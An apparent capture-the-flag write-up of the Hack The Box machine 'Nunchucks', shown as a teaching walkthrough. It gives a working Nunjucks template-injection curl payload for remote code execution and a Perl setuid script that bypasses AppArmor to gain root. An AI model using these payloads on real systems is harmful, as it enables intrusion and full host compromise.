---
layout: post
title:  "Nunchucks"
date:   2026-12-28 21:59:24 -0500
categories: HTB-machine linux easy
tags: HTB CTF writeup nunjucks ssti nodejs perl capabilities apparmor
---

{% raw %}
## Recon

I started with nmap and found three open ports.

```text
PORT     SERVICE   DETAIL
22/tcp   SSH       OpenSSH
80/tcp   HTTP      nginx, redirects to HTTPS
443/tcp  HTTPS     nginx + Node.js Express (nunchucks.htb)
```

The web server uses two vhosts: `nunchucks.htb` and `store.nunchucks.htb`.

## Foothold

On `store.nunchucks.htb` there is an email subscription form, which sends the data to `/api/submit`. The `email` field is vulnerable to SSTI (server side template injection) in Nunjucks. This happens because our input is rendered as part of the template.

We can use `range.constructor` to build a JavaScript function, then load `child_process` and run a command. I tested it with `id`.

```bash
curl -sk https://store.nunchucks.htb/api/submit \
  -H 'Content-Type: application/json' \
  -d '{"email":"{{range.constructor(\"return global.process.mainModule.require('"'"'child_process'"'"').execSync('"'"'id'"'"')\")()}}@test.com"}'
# uid=1000(david)
```

## User

The command runs as `david`, so we have RCE as this user and can get the user flag.

## Root

I found that `/usr/bin/perl` has the `cap_setuid+ep` capability. This means perl can call `setuid(0)` and become root.

There is an AppArmor profile for `/usr/bin/perl`, but we can bypass it with a shebang script. AppArmor profiles are based on the path. When we run the script directly, the kernel sees the script path and not `/usr/bin/perl`, so the profile is not applied.

I wrote this script to `/tmp/privesc.pl`. It sets the UID to 0 and then reads the root flag.

```perl
#!/usr/bin/perl
# AppArmor profile for /usr/bin/perl doesn't apply when perl
# is invoked via shebang (kernel sees script path, not /usr/bin/perl)
use POSIX qw(setuid);
POSIX::setuid(0);
exec("/bin/bash", "-c", "cat /root/root.txt");
```

Then make it executable and run it directly. Don't run it with `perl privesc.pl`, we need the shebang for the bypass.

```bash
chmod +x /tmp/privesc.pl
/tmp/privesc.pl  # runs as root via cap_setuid
```

Now we are root. After that, I removed the script from `/tmp`.
{% endraw %}
